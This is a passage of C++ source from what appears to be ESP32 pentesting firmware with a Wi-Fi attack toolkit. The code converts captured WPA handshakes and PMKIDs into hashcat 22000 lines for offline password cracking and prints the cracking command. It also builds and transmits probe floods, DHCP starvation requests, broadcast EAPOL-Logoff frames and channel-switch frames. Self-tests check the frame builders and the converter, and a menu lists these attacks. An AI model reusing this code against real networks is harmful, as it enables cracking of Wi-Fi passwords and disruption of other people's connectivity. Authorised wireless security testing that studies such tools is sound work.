    if (ack && !mic) {
        // Message 1 from the AP: dest is the station, source is the AP.
        const uint8_t *apMac = a2;
        const uint8_t *staMac = a1;
        tkStoreAnonce(apMac, staMac, key + 13);

        int kdLen = ((int)key[93] << 8) | key[94];
        if (kdLen <= 0 || 95 + kdLen > eapolLen) return "";
        if (!tkSsidFor(apMac, ssid)) return "";

        int i = 95;
        while (i + 3 <= 95 + kdLen) {
            uint8_t tag = key[i], tlen = key[i + 1];
            if (i + 2 + tlen > 95 + kdLen) break;
            // RSN KDE, exactly 20 bytes: DD 14 00 0F AC 04 <16-byte PMKID>
            if (tag == 0xDD && tlen == 20 && key[i + 2] == 0x00 && key[i + 3] == 0x0F && key[i + 4] == 0xAC &&
                key[i + 5] == 0x04) {
                line = "WPA*01*";
                tkHexFromBytes(line, &key[i + 6], 16);
                line += "*";
                tkHexFromBytes(line, apMac, 6);
                line += "*";
                tkHexFromBytes(line, staMac, 6);
                line += "*";
                tkHexFromBytes(line, (const uint8_t *)ssid, strlen(ssid));
                line += "***";
                *kind = 1;
                return line;
            }
            i += 2 + tlen;
        }
        return "";
    }

    if (!mic || ack) return ""; // want the supplicant's message 2
    // Message 2 from the station: dest is the AP, source is the station.
    const uint8_t *apMac = a1;
    const uint8_t *staMac = a2;
    if (!tkSsidFor(apMac, ssid)) return "";

    uint8_t anonce[32];
    if (!tkFindAnonce(apMac, staMac, anonce)) {
        if (unmatchedM2) (*unmatchedM2)++;
        return "";
    }

    line = "WPA*02*";
    tkHexFromBytes(line, key + 77, 16);
    line += "*";
    tkHexFromBytes(line, apMac, 6);
    line += "*";
    tkHexFromBytes(line, staMac, 6);
    line += "*";
    tkHexFromBytes(line, (const uint8_t *)ssid, strlen(ssid));
    line += "*";
    tkHexFromBytes(line, anonce, 32);
    line += "*";
    // hashcat recomputes the MIC over this field, so the 16 MIC bytes inside
    // the copy must be zero or the HMAC will never match. The real MIC is the
    // separate field above.
    static uint8_t buf[512];
    int len = eapolLen + 4;
    if (len > (int)sizeof(buf)) return "";
    memcpy(buf, eapol, len);
    memset(buf + 4 + 77, 0, 16);
    tkHexFromBytes(line, buf, len);
    line += "*00"; // message pair M1+M2
    *kind = 2;
    return line;
}

// Self-check: a synthetic message 1 (with a PMKID) and message 2 through the
// real parser. Runs on RAM only, so it proves the field offsets and the
// ANONCE pairing without needing a capture or an SD card.
String tkHashcatSelfTest() {
    // Known AP/station so the SSID lookup path is exercised for real.
    static const uint8_t ap[6] = {0x02, 0x11, 0x22, 0x33, 0x44, 0x55};
    static const uint8_t sta[6] = {0x02, 0xAA, 0xBB, 0xCC, 0xDD, 0xEE};
    static const uint8_t bcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
    tkApNameCount = 0;
    memcpy(tkApNames[0].bssid, ap, 6);
    strcpy(tkApNames[0].ssid, "TestNet");
    tkApNameCount = 1;
    tkAnonceCount = 0;

    static uint8_t f[256];
    // --- message 1: AP -> station, ACK set, no MIC, ANONCE + PMKID KDE ---
    memset(f, 0, sizeof(f));
    memset(f, 0x55, 24); // header addresses overwritten below
    f[0] = 0x08;
    memcpy(f + 4, sta, 6);
    memcpy(f + 10, ap, 6);
    memcpy(f + 16, ap, 6);
    static const uint8_t llc[8] = {0xAA, 0xAA, 0x03, 0x00, 0x00, 0x00, 0x88, 0x8E};
    memcpy(f + 24, llc, 8);
    uint8_t *e = f + 32;
    e[0] = 0x02;
    e[1] = 0x03;                          // EAPOL-Key
    uint16_t keyDataLen = 22;             // RSN KDE element
    uint16_t eapolLen = 95 + keyDataLen;
    e[2] = eapolLen >> 8;
    e[3] = eapolLen & 0xFF;
    uint8_t *k = e + 4;
    k[0] = 0x02;                 // RSN key descriptor
    k[1] = 0x00;                 // key info hi
    k[2] = 0x8A;                 // ACK + pairwise + ... (no MIC bit)
    for (int i = 0; i < 32; i++) k[13 + i] = (uint8_t)(0xA0 + i); // ANONCE
    k[93] = keyDataLen >> 8;
    k[94] = keyDataLen & 0xFF;
    k[95] = 0xDD;
    k[96] = 0x14; // 20
    k[97] = 0x00;
    k[98] = 0x0F;
    k[99] = 0xAC;
    k[100] = 0x04;
    for (int i = 0; i < 16; i++) k[101 + i] = (uint8_t)(0x10 + i); // PMKID
    int kind = 0;
    String l1 = tkFrameToLine(f, (uint32_t)32 + 4 + eapolLen, &kind, nullptr);

    // --- message 2: station -> AP, MIC set, no ACK ---
    memset(f, 0x55, sizeof(f));
    f[0] = 0x08;
    memcpy(f + 4, ap, 6);
    memcpy(f + 10, sta, 6);
    memcpy(f + 16, ap, 6);
    memcpy(f + 24, llc, 8);
    e = f + 32;
    e[0] = 0x02;
    e[1] = 0x03;
    e[2] = 0x00;
    e[3] = 95;
    k = e + 4;
    k[0] = 0x02;
    k[1] = 0x01; // key info hi: MIC bit
    k[2] = 0x0A;
    for (int i = 0; i < 32; i++) k[13 + i] = (uint8_t)(0xB0 + i); // SNONCE
    for (int i = 0; i < 16; i++) k[77 + i] = (uint8_t)(0xE0 + i); // MIC
    k[93] = 0x00;
    k[94] = 0x00;
    int unmatched = 0;
    int kind2 = 0;
    String l2 = tkFrameToLine(f, (uint32_t)32 + 4 + 95, &kind2, &unmatched);

    // Assertions: the shapes the reader of the file will rely on.
    int stars1 = 0, stars2 = 0;
    for (size_t i = 0; i < l1.length(); i++)
        if (l1[i] == '*') stars1++;
    for (size_t i = 0; i < l2.length(); i++)
        if (l2[i] == '*') stars2++;
    bool shapeOk = kind == 1 && l1.startsWith("WPA*01*") && stars1 == 8 && l1.endsWith("546573744e6574***") &&
                   kind2 == 2 && l2.startsWith("WPA*02*") && stars2 == 8 && l2.endsWith("*00");
    // The MIC must be the bytes at key+77, and the ANONCE the bytes from M1.
    bool fieldsOk = l2.indexOf("e0e1e2e3e4e5e6e7e8e9eaebecedeeef") > 0 &&
                    l2.indexOf("a0a1a2a3a4a5a6a7a8a9aaabacadaeaf") > 0 &&
                    l1.indexOf("101112131415161718191a1b1c1d1e1f") > 0;

    String r = "hashcat selftest: M1=";
    r += kind == 1 ? "pmkid" : "FAIL";
    r += " M2=";
    r += kind2 == 2 ? "handshake" : "FAIL";
    r += " fields=";
    r += fieldsOk ? "ok" : "FAIL";
    r += shapeOk && fieldsOk ? " PASS" : " FAIL";
    return r;
}

// Walks one capture and writes every complete hashcat line it can justify.
struct TkConvStats {
    int lines = 0;
    int pmkids = 0;
    int dataFrames = 0;
    int unmatched = 0;
    bool wrote = false;
};

// The actual pcap walk. Separated from the screen so a self-test can drive it
// with a capture it built itself.
static TkConvStats tkConvertPcap(FS *fs, const String &path, String &outPath, bool scanForNames = true) {
    TkConvStats st;
    File in = fs ? fs->open(path, FILE_READ) : File();
    if (!in) return st;

    uint8_t gh[24];
    if (in.read(gh, 24) != 24) {
        in.close();
        return st;
    }
    uint32_t linktype = gh[20] | (gh[21] << 8) | (gh[22] << 16) | ((uint32_t)gh[23] << 24);

    if (scanForNames) tkLoadApNames();
    tkAnonceCount = 0;

    outPath = path;
    outPath.replace(".pcap", ".hc22000");

    File out;
    while (in.available()) {
        uint8_t rh[16];
        if (in.read(rh, 16) != 16) break;
        uint32_t caplen = rh[8] | (rh[9] << 8) | (rh[10] << 16) | ((uint32_t)rh[11] << 24);
        if (caplen == 0 || caplen > 4096) break;
        static uint8_t pkt[4096];
        if (in.read(pkt, caplen) != (int)caplen) break;

        // 105 = raw 802.11, 127 = radiotap-prefixed 802.11. Both are accepted
        // because a capture may have been produced by another tool.
        const uint8_t *f = pkt;
        uint32_t flen = caplen;
        if (linktype == 127) {
            if (caplen < 4) continue;
            uint16_t rtLen = pkt[2] | (pkt[3] << 8);
            if (rtLen >= caplen) continue;
            f = pkt + rtLen;
            flen = caplen - rtLen;
        }
        if (flen > 32 && (f[0] == 0x08 || f[0] == 0x88)) st.dataFrames++;

        int kind = 0;
        String line = tkFrameToLine(f, flen, &kind, &st.unmatched);
        if (kind == 0) continue;

        if (!out) out = fs->open(outPath, FILE_WRITE);
        if (!out) break;
        out.println(line);
        st.lines++;
        st.wrote = true;
        if (kind == 1) st.pmkids++;
    }

    in.close();
    if (out) out.close();
    return st;
}

// Walks one capture and writes every complete hashcat line it can justify.
static void tkExportPcap(const String &path) {
    FS *fs = tkPcapFs();
    if (!fs) {
        displayError("No /BrucePCAP folder", true);
        return;
    }
    String outPath;
    TkConvStats st = tkConvertPcap(fs, path, outPath);

    drawMainBorderWithTitle("hashcat Result");
    padprintln("Source: " + path);
    padprintln("Data frames: " + String(st.dataFrames));
    padprintln("Usable lines: " + String(st.lines));
    padprintln("  handshakes: " + String(st.lines - st.pmkids));
    padprintln("  PMKID:      " + String(st.pmkids));
    if (st.unmatched) padprintln("M2 without M1: " + String(st.unmatched));
    if (st.lines == 0) {
        padprintln("");
        padprintln("Nothing complete was in the file.");
        padprintln("Run a handshake capture first,");
        padprintln("then export again.");
    } else {
        padprintln("");
        padprintln("Written: " + outPath);
        padprintln("hashcat -m 22000 <file> <wordlist>");
    }
    padprintln("");
    padprintln("Press any key.");
    while (!check(AnyKeyPress)) vTaskDelay(pdMS_TO_TICKS(20));
}

// End-to-end self-check: build a capture, run the real converter over it, then
// confirm the written file carries both line kinds. Deleted afterwards.
static String tkPcapRoundTrip() {
    FS *fs = tkPcapFsForWrite();
    if (!fs) return "pcapselftest: no writable storage";

    const String pcapPath = "/BrucePCAP/_selftest.pcap";
    File f = fs->open(pcapPath, FILE_WRITE);
    if (!f) return "pcapselftest: cannot write capture";

    uint8_t gh[24] = {0};
    const uint32_t magic = 0xa1b2c3d4, snaplen = 2500, network = 105;
    const uint16_t vmaj = 2, vmin = 4;
    memcpy(gh + 0, &magic, 4);
    memcpy(gh + 4, &vmaj, 2);
    memcpy(gh + 6, &vmin, 2);
    memcpy(gh + 16, &snaplen, 4);
    memcpy(gh + 20, &network, 4);
    f.write(gh, 24);

    // Same frames the RAM self-test builds, written as pcap records.
    const int m1len = 32 + 4 + 117, m2len = 32 + 4 + 95;
    static uint8_t m1[256], m2[256];
    memset(m1, 0, sizeof(m1));
    memset(m2, 0, sizeof(m2));
    static const uint8_t ap[6] = {0x02, 0x11, 0x22, 0x33, 0x44, 0x55};
    static const uint8_t sta[6] = {0x02, 0xAA, 0xBB, 0xCC, 0xDD, 0xEE};
    static const uint8_t llc[8] = {0xAA, 0xAA, 0x03, 0x00, 0x00, 0x00, 0x88, 0x8E};

    m1[0] = 0x08;
    memcpy(m1 + 4, sta, 6);
    memcpy(m1 + 10, ap, 6);
    memcpy(m1 + 16, ap, 6);
    memcpy(m1 + 24, llc, 8);
    uint8_t *e = m1 + 32;
    e[0] = 0x02;
    e[1] = 0x03;
    e[2] = 117 >> 8;
    e[3] = 117 & 0xFF; // EAPOL body length: 95 + 22
    uint8_t *k = e + 4;
    k[0] = 0x02;
    k[1] = 0x00;
    k[2] = 0x8A;
    for (int i = 0; i < 32; i++) k[13 + i] = (uint8_t)(0xA0 + i);
    k[93] = 0x00;
    k[94] = 22;
    k[95] = 0xDD;
    k[96] = 0x14;
    k[97] = 0x00;
    k[98] = 0x0F;
    k[99] = 0xAC;
    k[100] = 0x04;
    for (int i = 0; i < 16; i++) k[101 + i] = (uint8_t)(0x10 + i);

    m2[0] = 0x08;
    memcpy(m2 + 4, ap, 6);
    memcpy(m2 + 10, sta, 6);
    memcpy(m2 + 16, ap, 6);
    memcpy(m2 + 24, llc, 8);
    e = m2 + 32;
    e[0] = 0x02;
    e[1] = 0x03;
    e[2] = 0x00;
    e[3] = 95; // EAPOL body length, no key data
    k = e + 4;
    k[0] = 0x02;
    k[1] = 0x01;
    k[2] = 0x0A;
    for (int i = 0; i < 32; i++) k[13 + i] = (uint8_t)(0xB0 + i);
    for (int i = 0; i < 16; i++) k[77 + i] = (uint8_t)(0xE0 + i);

    const uint8_t *frames[2] = {m1, m2};
    const int lens[2] = {m1len, m2len};
    for (int n = 0; n < 2; n++) {
        uint8_t rh[16] = {0};
        uint32_t ts = (uint32_t)n, cl = (uint32_t)lens[n];
        memcpy(rh + 0, &ts, 4);
        memcpy(rh + 8, &cl, 4);
        memcpy(rh + 12, &cl, 4);
        f.write(rh, 16);
        f.write(frames[n], lens[n]);
    }
    f.close();

    String outPath;
    // Pre-seed the BSSID -> SSID table so this test does not depend on a scan.
    tkApNameCount = 0;
    memcpy(tkApNames[0].bssid, ap, 6);
    strcpy(tkApNames[0].ssid, "TestNet");
    tkApNameCount = 1;
    TkConvStats st = tkConvertPcap(fs, pcapPath, outPath, false);

    // Read the produced file back.
    int got01 = 0, got02 = 0, zerosInMic = 0;
    int micFieldLen = 0, eapolFieldLen = 0;
    File r = st.wrote ? fs->open(outPath, FILE_READ) : File();
    if (r) {
        while (r.available()) {
            String line = r.readStringUntil('\n');
            if (line.startsWith("WPA*01*")) got01++;
            if (!line.startsWith("WPA*02*")) continue;
            got02++;
            // Fields: 0 WPA, 1 02, 2 MIC, 3 AP, 4 STA, 5 ESSID, 6 ANONCE,
            // 7 EAPOL, 8 message pair. The EAPOL copy must carry the MIC zeroed
            // and must not repeat the real MIC anywhere inside it.
            String fields[9];
            int fi = 0, start = 0;
            for (int i = 0; i <= (int)line.length() && fi < 9; i++) {
                if (i == (int)line.length() || line[i] == '*') {
                    fields[fi++] = line.substring(start, i);
                    start = i + 1;
                }
            }
            if (fi != 9) continue;
            micFieldLen = fields[2].length();
            eapolFieldLen = fields[7].length();
            bool micInsideEapol = fields[7].indexOf(fields[2]) >= 0;
            // 32 hex chars of zeros = the 16-byte MIC slot. The descriptor also
            // has a 16-byte zero IV, so check the exact slot: EAPOL header (4)
            // + MIC offset (77) = byte 81, i.e. hex chars 162..194.
            bool micZeroed = fields[7].length() >= 194 &&
                             fields[7].substring(162, 194) == "00000000000000000000000000000000";
            if (!micInsideEapol && micZeroed) zerosInMic = 1;
            else zerosInMic = -1;
        }
        r.close();
    }

    fs->remove(pcapPath);
    if (st.wrote) fs->remove(outPath);

    bool ok = st.lines == 2 && got01 == 1 && got02 == 1 && zerosInMic == 1;
    String res = "pcapselftest: converter=";
    res += ok ? "PASS" : "FAIL";
    res += " lines=" + String(st.lines) + " pmkid=" + String(got01) + " hs=" + String(got02);
    res += " mic_zeroed=" + String(zerosInMic == 1 ? "yes" : "no");
    res += " micLen=" + String(micFieldLen) + " eapolHexLen=" + String(eapolFieldLen);
    return res;
}

void wifiHashcatExport() {
    FS *fs = tkPcapFs();
    if (!fs) {
        displayError("No /BrucePCAP folder", true);
        return;
    }
    static String files[12];
    int n = tkListPcaps(fs, files, 12);
    if (n == 0) {
        displayError("No .pcap in /BrucePCAP", true);
        return;
    }

    options.clear();
    for (int i = 0; i < n; i++) {
        String p = files[i];
        options.push_back({p.c_str(), [p]() { tkExportPcap(p); }});
    }
    options.push_back({"Back", []() { returnToMenu = true; }});
    addOptionToMainMenu();
    loopOptions(options);
}

// -----------------------------------------------------------------------------
// headless entry point: every feature is reachable from the serial CLI so it
// can be measured without driving custom-drawn screens. Returns a report line.
// -----------------------------------------------------------------------------

// Counts deauth/disassoc beacons and duplicate SSIDs for `seconds` and reports.
String wifiToolkitReport(const String &what, uint32_t seconds) {
    if (what == "recon") {
        tkBringUpAp();
        struct netif *nif = netif_default;
        int neighbours = 0;
        if (nif) {
            for (int i = 0; i < ARP_TABLE_SIZE; i++) {
                ip4_addr_t *ip = NULL;
                struct eth_addr *eth = NULL;
                if (etharp_get_entry(i, &ip, &nif, &eth) && eth) neighbours++;
            }
        }
        int n = WiFi.scanNetworks(false, true);
        int twins = 0, openAps = 0, wpa3 = 0;
        struct Rec {
            uint8_t b[6];
            char s[33];
        };
        static Rec recs[64];
        int rc = 0;
        for (int i = 0; i < n && rc < 64; i++) {
            const uint8_t *b = WiFi.BSSID(i);
            if (!b) continue;
            memcpy(recs[rc].b, b, 6);
            String ss = WiFi.SSID(i);
            strncpy(recs[rc].s, ss.c_str(), 32);
            recs[rc].s[32] = 0;
            if (WiFi.encryptionType(i) == WIFI_AUTH_OPEN) openAps++;
            if (WiFi.encryptionType(i) == WIFI_AUTH_WPA3_PSK ||
                WiFi.encryptionType(i) == WIFI_AUTH_WPA2_WPA3_PSK)
                wpa3++;
            rc++;
        }
        for (int i = 0; i < rc; i++) {
            if (!recs[i].s[0]) continue;
            for (int j = i + 1; j < rc; j++) {
                if (recs[j].s[0] && strcmp(recs[i].s, recs[j].s) == 0 &&
                    memcmp(recs[i].b, recs[j].b, 6) != 0)
                    twins++;
            }
        }
        WiFi.scanDelete();
        return "recon: aps=" + String(n) + " twins=" + String(twins) + " open=" + String(openAps) +
               " wpa3=" + String(wpa3) + " arp_neighbours=" + String(neighbours);
    }

    if (what == "airspace") {
        tkBringUpAp();
        esp_wifi_set_promiscuous_rx_cb(tkSnifferCb);
        esp_wifi_set_promiscuous(true);
        tkDeauthCount = 0;
        tkDisassocCount = 0;
        tkBeaconCount = 0;
        tkProbeRespCount = 0;
        uint32_t end = millis() + seconds * 1000UL;
        uint8_t ch = 1;
        while (millis() < end) {
            tkChannel(ch);
            ch = (ch >= 13) ? 1 : ch + 1;
            vTaskDelay(pdMS_TO_TICKS(120));
        }
        esp_wifi_set_promiscuous(false);
        return "airspace: deauth=" + String((unsigned)tkDeauthCount) +
               " disassoc=" + String((unsigned)tkDisassocCount) +
               " beacon=" + String((unsigned)tkBeaconCount) +
               " probe_resp=" + String((unsigned)tkProbeRespCount);
    }

    if (what == "probe") {
        tkBringUpAp();
        uint8_t frame[64];
        uint32_t built = 0, accepted = 0;
        uint32_t end = millis() + seconds * 1000UL;
        while (millis() < end) {
            for (int i = 0; i < 20; i++) {
                uint8_t mac[6];
                tkRandomMac(mac);
                String ssid = "Probe" + String((int)random(1000));
                int len = tkBuildProbe(frame, mac, ssid.c_str());
                if (tkTx(frame, len)) accepted++;
                built++;
            }
            vTaskDelay(pdMS_TO_TICKS(10));
        }
        return "probe: built=" + String((unsigned)built) + " accepted=" + String((unsigned)accepted);
    }

    if (what == "dhcp") {
        uint8_t frame[512];
        uint32_t built = 0, accepted = 0;
        uint32_t end = millis() + seconds * 1000UL;
        tkBringUpAp();
        while (millis() < end) {
            uint8_t mac[6];
            tkRandomMac(mac);
            int len = tkBuildDhcpDiscover(frame, mac, esp_random());
            if (tkTx(frame, len)) accepted++;
            built++;
            vTaskDelay(pdMS_TO_TICKS(5));
        }
        return "dhcp: built=" + String((unsigned)built) + " accepted=" + String((unsigned)accepted);
    }

    if (what == "eapol" || what == "csa") {
        // Broadcast variants: no target needed, proves the frame is accepted.
        tkBringUpAp();
        tkChannel(1);
        uint8_t frame[64];
        int len;
        if (what == "eapol") {
            static const uint8_t bcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
            len = tkBuildEapolLogoff(frame, bcast, bcast);
        } else {
            static const uint8_t bcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
            len = tkBuildCsa(frame, bcast, 11, 1);
        }
        uint32_t accepted = 0, built = 0;
        uint32_t end = millis() + seconds * 1000UL;
        while (millis() < end) {
            if (tkTx(frame, len)) accepted++;
            built++;
            vTaskDelay(pdMS_TO_TICKS(10));
        }
        return what + ": frame_len=" + String(len) + " built=" + String((unsigned)built) +
               " accepted=" + String((unsigned)accepted);
    }

    if (what == "hashcat") {
        FS *fs = tkPcapFs();
        if (!fs) return "hashcat: no /BrucePCAP folder";
        static String files[12];
        int n = tkListPcaps(fs, files, 12);
        return "hashcat: pcaps=" + String(n) + (n ? " newest=" + files[n - 1] : "");
    }

    if (what == "hcselftest") return tkHashcatSelfTest();

    if (what == "pcapselftest") return tkPcapRoundTrip();

    if (what == "framesselftest") return tkFrameSelfTest();

    return "toolkit: unknown target, use airspace|recon|probe|dhcp|eapol|csa|hashcat|hcselftest|pcapselftest|framesselftest";
}

// Self-check for the frame builders: length fields must match what was really
// written, or the AP silently drops the frame. Asserts on the bytes themselves.
String tkFrameSelfTest() {
    static uint8_t f[600];
    int fails = 0;
    String detail;

    // --- probe request: SSID element must describe the payload it carries ---
    memset(f, 0, sizeof(f));
    {
        uint8_t mac[6] = {0x02, 0x01, 0x02, 0x03, 0x04, 0x05};
        int len = tkBuildProbe(f, mac, "TestNet");
        bool ok = len == 24 + 2 + 7 && f[0] == 0x40 && f[24] == 0x00 && f[25] == 7 &&
                  memcmp(f + 26, "TestNet", 7) == 0;
        if (!ok) {
            fails++;
            detail += " probe(len=" + String(len) + ")";
        }
    }

    // --- CSA: one action frame, category 0 action 4, 5-byte body ---
    memset(f, 0, sizeof(f));
    {
        uint8_t bssid[6] = {0x02, 0x11, 0x22, 0x33, 0x44, 0x55};
        int len = tkBuildCsa(f, bssid, 11, 1);
        bool ok = len == 24 + 5 && f[0] == 0xD0 && f[24] == 0x00 && f[25] == 0x04 && f[26] == 0x01 &&
                  f[27] == 11 && f[28] == 1;
        if (!ok) {
            fails++;
            detail += " csa(len=" + String(len) + ")";
        }
    }

    // --- EAPOL-Logoff: 802.1X type 2, zero length ---
    memset(f, 0, sizeof(f));
    {
        uint8_t dest[6] = {0x02, 0xAA, 0xBB, 0xCC, 0xDD, 0xEE};
        uint8_t bssid[6] = {0x02, 0x11, 0x22, 0x33, 0x44, 0x55};
        int len = tkBuildEapolLogoff(f, dest, bssid);
        const uint8_t *e = f + 24 + 8;
        bool ok = len == 24 + 8 + 4 && f[0] == 0x08 && e[0] == 0x02 && e[1] == 0x02 && e[2] == 0x00 &&
                  e[3] == 0x00;
        if (!ok) {
            fails++;
            detail += " eapol(len=" + String(len) + ")";
        }
    }

    // --- DHCP DISCOVER: IPv4/UDP lengths must equal the bytes present ---
    memset(f, 0, sizeof(f));
    {
        uint8_t mac[6] = {0x02, 0x01, 0x02, 0x03, 0x04, 0x05};
        int len = tkBuildDhcpDiscover(f, mac, 0x11223344);
        const uint8_t *ip = f + 24 + 8;
        const uint8_t *udp = ip + 20;
        uint16_t ipTotal = ((uint16_t)ip[2] << 8) | ip[3];
        uint16_t udpLen = ((uint16_t)udp[4] << 8) | udp[5];
        int bootpBytes = len - 24 - 8 - 20 - 8;
        bool ok = len == 24 + 8 + ipTotal && ipTotal == 20 + udpLen && udpLen == 8 + bootpBytes &&
                  bootpBytes == 244 && udp[0] == 0x00 && udp[1] == 0x44 && udp[2] == 0x00 &&
                  udp[3] == 0x43 && ip[9] == 17 && ip[16] == 0xFF && ip[19] == 0xFF;
        // The IP checksum must validate over the header as written.
        if (ok) {
            uint32_t sum = 0;
            for (int i = 0; i < 20; i += 2) sum += ((uint16_t)ip[i] << 8) | ip[i + 1];
            while (sum >> 16) sum = (sum & 0xFFFF) + (sum >> 16);
            ok = (uint16_t)sum == 0xFFFF;
        }
        if (!ok) {
            fails++;
            detail += " dhcp(len=" + String(len) + " ip=" + String((unsigned)ipTotal) + " udp=" +
                      String((unsigned)udpLen) + " bootp=" + String(bootpBytes) + ")";
        }
    }

    String r = "frames selftest: ";
    r += fails == 0 ? "PASS" : "FAIL";
    if (fails) r += detail;
    return r;
}

// -----------------------------------------------------------------------------
// menu
// -----------------------------------------------------------------------------
void wifiToolkitMenu() {
    options = {
        {"Airspace Monitor", wifiAirspaceMonitor},
        {"Recon & Services", wifiReconScan            },
        {"hashcat 22000",    wifiHashcatExport        },
        {"Probe Flood",      wifiProbeFlood           },
        {"WPA3 / PMF Audit", wifiWpa3Audit            },
        {"DHCP Starvation",  wifiDhcpStarvation       },
        {"EAPOL Logoff",     wifiEapolLogoff          },
        {"Channel Switch",   wifiChannelSwitchAtk     },
        {"Isolation Test",   wifiGtkAbuse             },
        {"Back",             []() { returnToMenu = true; }},
    };
    addOptionToMainMenu();
    loopOptions(options);
}

#endif
